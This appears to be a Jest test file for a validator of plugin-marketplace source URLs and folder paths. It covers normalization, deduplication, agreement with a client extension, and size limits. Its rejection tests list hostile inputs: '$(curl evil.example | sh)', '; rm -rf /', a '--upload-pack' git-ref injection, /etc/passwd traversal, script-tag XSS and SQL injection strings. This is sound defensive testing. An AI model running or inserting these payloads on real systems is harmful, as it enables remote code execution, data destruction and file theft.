import {
  PLUGIN_MARKETPLACE_ISSUES as ISSUES,
  PLUGIN_MARKETPLACE_CLIENT_LIMITS,
  PLUGIN_MARKETPLACE_LIMITS,
  SERVICE_JSON_BODY_LIMIT_BYTES,
  WORST_CASE_BYTES_PER_CHARACTER,
} from '../../constants/plugin-marketplace.constants';
import {
  extensionMarketplaceAllowed,
  extensionMarketplaceLocation,
} from '../../__fixtures__/extension-organization-policy.contract';
import {
  dedupeMarketplaceSources,
  marketplaceSourceProblem,
  normalizeMarketplaceSource,
} from '../plugin-marketplace-source.utility';

const ACCEPTED = [
  'https://plugins.acme.example',
  'https://plugins.acme.example/',
  'https://plugins.acme.example/catalog/v1/index.json',
  'https://plugins.acme.example:8443/market?channel=stable',
  'git+https://github.com/acme/plugins.git',
  'git+https://github.com/acme/plugins.git#main',
  'git+https://github.com/acme/plugins.git#release/1.2.0',
  '/opt/acme/plugins',
  '/opt/acme/plugin store/',
  'C:\\Acme\\Plugins',
  'C:/Acme/Plugins/',
  'd:\\Program Files\\Acme',
  '  https://plugins.acme.example  ',
  'https://m\u00fcnchen.example/market',
  'https://[::1]:8443/market',
  'https://10.0.0.5/market',
];

// [source, the issue code it must raise]
const REFUSED: readonly (readonly [string, string])[] = [
  ['', ISSUES.empty],
  ['   ', ISSUES.empty],
  ['http://plugins.acme.example', ISSUES.unsupportedScheme],
  ['HTTPS://plugins.acme.example', ISSUES.unsupportedScheme],
  ['ftp://plugins.acme.example', ISSUES.unsupportedScheme],
  ['file:///etc/passwd', ISSUES.unsupportedScheme],
  ['javascript:alert(1)', ISSUES.unsupportedScheme],
  ['data:text/html;base64,PGgxPg==', ISSUES.unsupportedScheme],
  ['git+http://github.com/acme/plugins.git', ISSUES.unsupportedScheme],
  ['git+ssh://git@github.com/acme/plugins.git', ISSUES.unsupportedScheme],
  ['plugins.acme.example', ISSUES.unsupportedScheme],
  ['relative/folder', ISSUES.unsupportedScheme],
  ['\\\\fileserver\\share\\plugins', ISSUES.unsupportedScheme],
  ['*', ISSUES.unsupportedScheme],
  ['https://', ISSUES.unsupportedScheme],
  ['https://exa mple.com', ISSUES.invalidUrl],
  ['https://example.com/a b', ISSUES.invalidUrl],
  ['https://trusted.example\\@evil.example', ISSUES.invalidUrl],
  ['https://user:secret@plugins.acme.example', ISSUES.credentialsInUrl],
  ['https://token@plugins.acme.example', ISSUES.credentialsInUrl],
  ['git+https://user:secret@github.com/acme/plugins.git', ISSUES.credentialsInUrl],
  ['git+https://github.com/acme/plugins.git?token=abc', ISSUES.queryInGitUrl],
  ['git+https://github.com/acme/plugins.git#', ISSUES.invalidGitRef],
  ['git+https://github.com/acme/plugins.git#--upload-pack=x', ISSUES.invalidGitRef],
  ['git+https://github.com/acme/plugins.git#a..b', ISSUES.invalidGitRef],
  ['git+https://github.com/acme/plugins.git#main.lock', ISSUES.invalidGitRef],
  ['git+https://github.com/acme/plugins.git#a b', ISSUES.invalidGitRef],
  ['git+https://github.com/acme/plugins.git#$(id)', ISSUES.invalidGitRef],
  // A URL parser accepts these; no address is a dot-only or backtick host.
  ['https://../../etc/passwd', ISSUES.invalidUrl],
  ['https://%2e%2e/%2e%2e/etc/passwd', ISSUES.invalidUrl],
  ['https://`id`', ISSUES.invalidUrl],
  ['https://plugins.acme.example/"onload=x', ISSUES.invalidUrl],
  ['/', ISSUES.invalidFolder],
  ['///', ISSUES.invalidFolder],
  // Normalizing `/ /` leaves `/ `, which the client would trim again: not a fixpoint.
  ['/ /', ISSUES.invalidFolder],
  ['C:\\', ISSUES.invalidFolder],
  ['c:/', ISSUES.invalidFolder],
  ['/opt/../etc', ISSUES.invalidFolder],
  ['C:\\Acme\\..\\Windows', ISSUES.invalidFolder],
  ['https://plugins.acme.example/\u0000', ISSUES.hiddenCharacters],
  ['https://plugins.acme.example/\u001b[31m', ISSUES.hiddenCharacters],
  ['https://plugins.acme.example/\u200b', ISSUES.hiddenCharacters],
  ['https://plugins.acme.example/\u202e', ISSUES.hiddenCharacters],
  ['/opt/acme\u2028plugins', ISSUES.hiddenCharacters],
  ['/opt/acme\tplugins', ISSUES.hiddenCharacters],
  ['/opt/acme\nplugins', ISSUES.hiddenCharacters],
];

describe('marketplaceSourceProblem', () => {
  it.each(ACCEPTED)('accepts %j', (source) => {
    expect(marketplaceSourceProblem(source)).toBeUndefined();
  });

  it.each(REFUSED)('refuses %j with %s', (source, issue) => {
    expect(marketplaceSourceProblem(source)).toBe(issue);
  });

  it('refuses shell and markup injection strings in every position', () => {
    for (const hostile of [
      '$(curl evil.example | sh)',
      '`id`',
      '; rm -rf /',
      "' OR '1'='1",
      '<script>alert(1)</script>',
      '{{constructor.constructor("return process")()}}',
      '../../etc/passwd',
      '%2e%2e/%2e%2e/etc/passwd',
    ]) {
      expect(marketplaceSourceProblem(hostile)).toBeDefined();
      expect(marketplaceSourceProblem(`https://${hostile}`)).toBeDefined();
      expect(marketplaceSourceProblem(`git+https://h.example/r.git#${hostile}`)).toBeDefined();
    }
  });
});

describe('normalizeMarketplaceSource and dedupeMarketplaceSources', () => {
  it('trims and strips trailing separators exactly as the extension does', () => {
    expect(normalizeMarketplaceSource('  https://m.example///  ')).toBe('https://m.example');
    expect(normalizeMarketplaceSource('C:\\Acme\\Plugins\\')).toBe('C:\\Acme\\Plugins');
  });

  it('keeps the first spelling of entries the client would compare as equal', () => {
    expect(
      dedupeMarketplaceSources([
        'https://a.example/',
        'https://b.example',
        'https://a.example',
        ' https://b.example ',
      ]),
    ).toEqual(['https://a.example', 'https://b.example']);
  });

  // Also runs on stored rows during the effective-policy intersection.
  it('normalizes a long run of separators in linear time', () => {
    const hostile = `${'/'.repeat(100_000)}a${'\\'.repeat(100_000)}`;
    const started = performance.now();

    const normalized = normalizeMarketplaceSource(hostile);

    expect(performance.now() - started).toBeLessThan(500);
    expect(normalized).toBe(`${'/'.repeat(100_000)}a`);
  });

  it('is case-sensitive, because the extension compares exact strings', () => {
    expect(dedupeMarketplaceSources(['https://A.example', 'https://a.example'])).toHaveLength(2);
  });
});

describe('contract with the extension (apps/claw-coding-agent)', () => {
  it('everything the service accepts is something the extension can resolve and match', () => {
    for (const source of ACCEPTED) {
      const stored = normalizeMarketplaceSource(source);
      expect(extensionMarketplaceLocation(stored)).toBeDefined();
      expect(extensionMarketplaceAllowed(source, [stored])).toBe(true);
    }
  });

  it('a member cannot reach a marketplace the list does not name', () => {
    const list = ['https://plugins.acme.example'];
    expect(extensionMarketplaceAllowed('https://plugins.acme.example/', list)).toBe(true);
    expect(extensionMarketplaceAllowed('https://plugins.acme.example.evil.example', list)).toBe(
      false,
    );
    expect(extensionMarketplaceAllowed('https://evil.example/plugins.acme.example', list)).toBe(
      false,
    );
    expect(extensionMarketplaceAllowed('https://plugins.acme.example', [])).toBe(false);
  });

  // The copy follows the extension's `trimTrailing`, which replaced `/[\\/]+$/u`: that pattern
  // took 13.9 seconds on 200,000 separators ending in a letter (measured 2026-11-29).
  it('compares like the former trailing-separator pattern, in linear time', () => {
    const formerNormalize = (source: string): string => source.trim().replace(/[\\/]+$/u, '');
    const texts: string[] = [''];
    for (let size = 1; size <= 4; size += 1) {
      for (const prefix of texts.filter((text) => text.length === size - 1)) {
        for (const piece of ['/', '\\', 'a', ' ']) texts.push(prefix + piece);
      }
    }
    const disagreements = texts.flatMap((source) =>
      texts.filter(
        (allowed) =>
          extensionMarketplaceAllowed(source, [allowed]) !==
          (formerNormalize(source) === formerNormalize(allowed)),
      ),
    );
    expect(disagreements).toEqual([]);

    const hostile = `${'/'.repeat(199_999)}x`;
    const started = performance.now();
    expect(extensionMarketplaceAllowed(`${hostile}\\/`, [hostile])).toBe(true);
    expect(performance.now() - started).toBeLessThan(500);
  });

  // The extension is the source of the format, so a property over generated
  // input is a cheap way to find a string the service accepts that it rejects.
  it('holds for 5000 seeded random strings: accepted implies resolvable, stable and idempotent', () => {
    const fragments = [
      'https://',
      'http://',
      'git+https://',
      'git+',
      '/',
      '\\',
      'C:',
      'c:\\',
      '..',
      '#',
      '?',
      '@',
      ':',
      ' ',
      '\t',
      '\u200b',
      'a',
      'Z',
      '9',
      '.git',
      '.lock',
      'main',
      'example.com',
      'user:pw@',
      '%2e',
      '\u0000',
      '--x',
    ];
    let seed = 20_261_128;
    const next = (): number => {
      seed = (Math.imul(seed, 1_664_525) + 1_013_904_223) >>> 0;
      return seed;
    };
    let accepted = 0;
    for (let index = 0; index < 5_000; index += 1) {
      const length = 1 + (next() % 7);
      const source = Array.from({ length }, () => fragments[next() % fragments.length]).join('');
      if (marketplaceSourceProblem(source) !== undefined) continue;
      accepted += 1;
      const stored = normalizeMarketplaceSource(source);
      expect(extensionMarketplaceLocation(stored)).toBeDefined();
      expect(marketplaceSourceProblem(stored)).toBeUndefined();
      expect(normalizeMarketplaceSource(stored)).toBe(stored);
      expect(extensionMarketplaceAllowed(source, [stored])).toBe(true);
    }
    // The generator must actually reach the accept path, or the property is vacuous.
    expect(accepted).toBeGreaterThan(20);
  });
});

describe('size bounds', () => {
  it('are never looser than what the extension parses', () => {
    expect(PLUGIN_MARKETPLACE_LIMITS.entries).toBeLessThanOrEqual(
      PLUGIN_MARKETPLACE_CLIENT_LIMITS.entries,
    );
    expect(PLUGIN_MARKETPLACE_LIMITS.entryLength).toBeLessThanOrEqual(
      PLUGIN_MARKETPLACE_CLIENT_LIMITS.entryLength,
    );
  });

  // rules/11 item 8: the field alone, at six bytes per character, fits the JSON limit.
  it('fit the service JSON body limit at the worst case of six bytes per character', () => {
    const worstCase =
      PLUGIN_MARKETPLACE_LIMITS.entries *
      PLUGIN_MARKETPLACE_LIMITS.entryLength *
      WORST_CASE_BYTES_PER_CHARACTER;
    expect(worstCase).toBeLessThan(SERVICE_JSON_BODY_LIMIT_BYTES);
  });
});
